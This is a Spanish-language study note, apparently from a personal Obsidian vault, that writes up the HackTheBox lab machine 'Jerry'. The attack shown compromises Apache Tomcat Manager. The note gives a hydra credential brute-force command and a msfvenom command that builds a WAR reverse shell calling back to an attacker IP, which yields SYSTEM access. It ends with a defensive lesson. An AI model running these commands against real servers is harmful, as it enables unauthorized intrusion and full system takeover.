---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Jerry"
formato: máquina
leido: 
aliases:
  - HTB Jerry
  - Jerry
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-jerry

## De qué va

Máquina **Jerry** de HackTheBox (Windows, Muy fácil, retirada). Un solo paso: **Tomcat Manager** con credenciales + despliegue de un **WAR malicioso** = RCE. No hay privesc porque Tomcat ya corre como **SYSTEM**.

## Cadena en una línea

`nmap` → sólo `:8080` **Apache Tomcat 7.0.88** → *Manager App* con credenciales (expuestas; si no, `hydra` contra `/manager/html`) → despliego `reverse.war` (`msfvenom -p java/shell_reverse_tcp`) → shell que **ya es `nt authority\system`** → ambas flags.

## Foothold y root — WAR en Tomcat Manager

> **Técnica:** [[Payload generado con msfvenom]] · [[msfvenom - matriz de referencia]] · [[Webshell]] · [[Shell - conexión reversa]]
>
> 1. La *Manager App* pide auth básica. Las credenciales están expuestas en el sitio (alternativa: `hydra -L users -P passwords <IP> http-get /manager/html` con la wordlist típica de Tomcat). Uso Burp para mandar un `Authorization: Basic` limpio y entrar.
> 2. Genero un WAR con reverse shell y lo despliego en *WAR file to deploy*:
>    ```bash
>    msfvenom -p java/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f war -o reverse.war
>    ```
> 3. **Confirma:** la app se ejecuta al desplegarse → shell. `whoami` → **`nt authority\system`**. Sin privesc: leo las dos flags directo.

^pwn

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Payload generado con msfvenom]] (`war`) · [[Webshell]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-jerry`)
- [ ] Candidato a fila de matriz (`[[Webshells - matriz de referencia]]`): **WAR de reverse shell desplegado en Tomcat Manager** como webshell "nativa" del contenedor de aplicaciones.

## Notas

La lección es defensiva: **un servicio web corriendo como SYSTEM convierte cualquier RCE en compromiso total e instantáneo**. El acceso al Manager de Tomcat ya es RCE (deploy de WAR); que además corra como SYSTEM elimina todo el privesc.
